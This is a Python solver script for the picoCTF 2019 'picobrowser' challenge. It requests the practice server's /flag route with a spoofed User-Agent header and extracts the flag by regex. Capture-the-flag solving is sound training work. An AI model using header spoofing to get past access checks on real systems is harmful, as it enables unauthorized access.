#!/usr/bin/env python3
"""
picoCTF 2019 picobrowser: header-based access gate.
The /flag route returns the flag only when User-Agent is exactly picobrowser.
"""
import re
import sys
import time

import requests


BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://fickle-tempest.picoctf.net:55247"
FLAG_RE = re.compile(r"picoCTF\{[^}]+\}")


def main() -> None:
    started = time.monotonic()
    response = requests.get(
        BASE + "/flag",
        headers={"User-Agent": "picobrowser"},
        timeout=15,
    )
    response.raise_for_status()

    match = FLAG_RE.search(response.text)
    if not match:
        print(response.text)
        raise SystemExit("flag not found in response")

    print(match.group(0))
    print(f"runtime: {time.monotonic() - started:.1f}s")


if __name__ == "__main__":
    main()
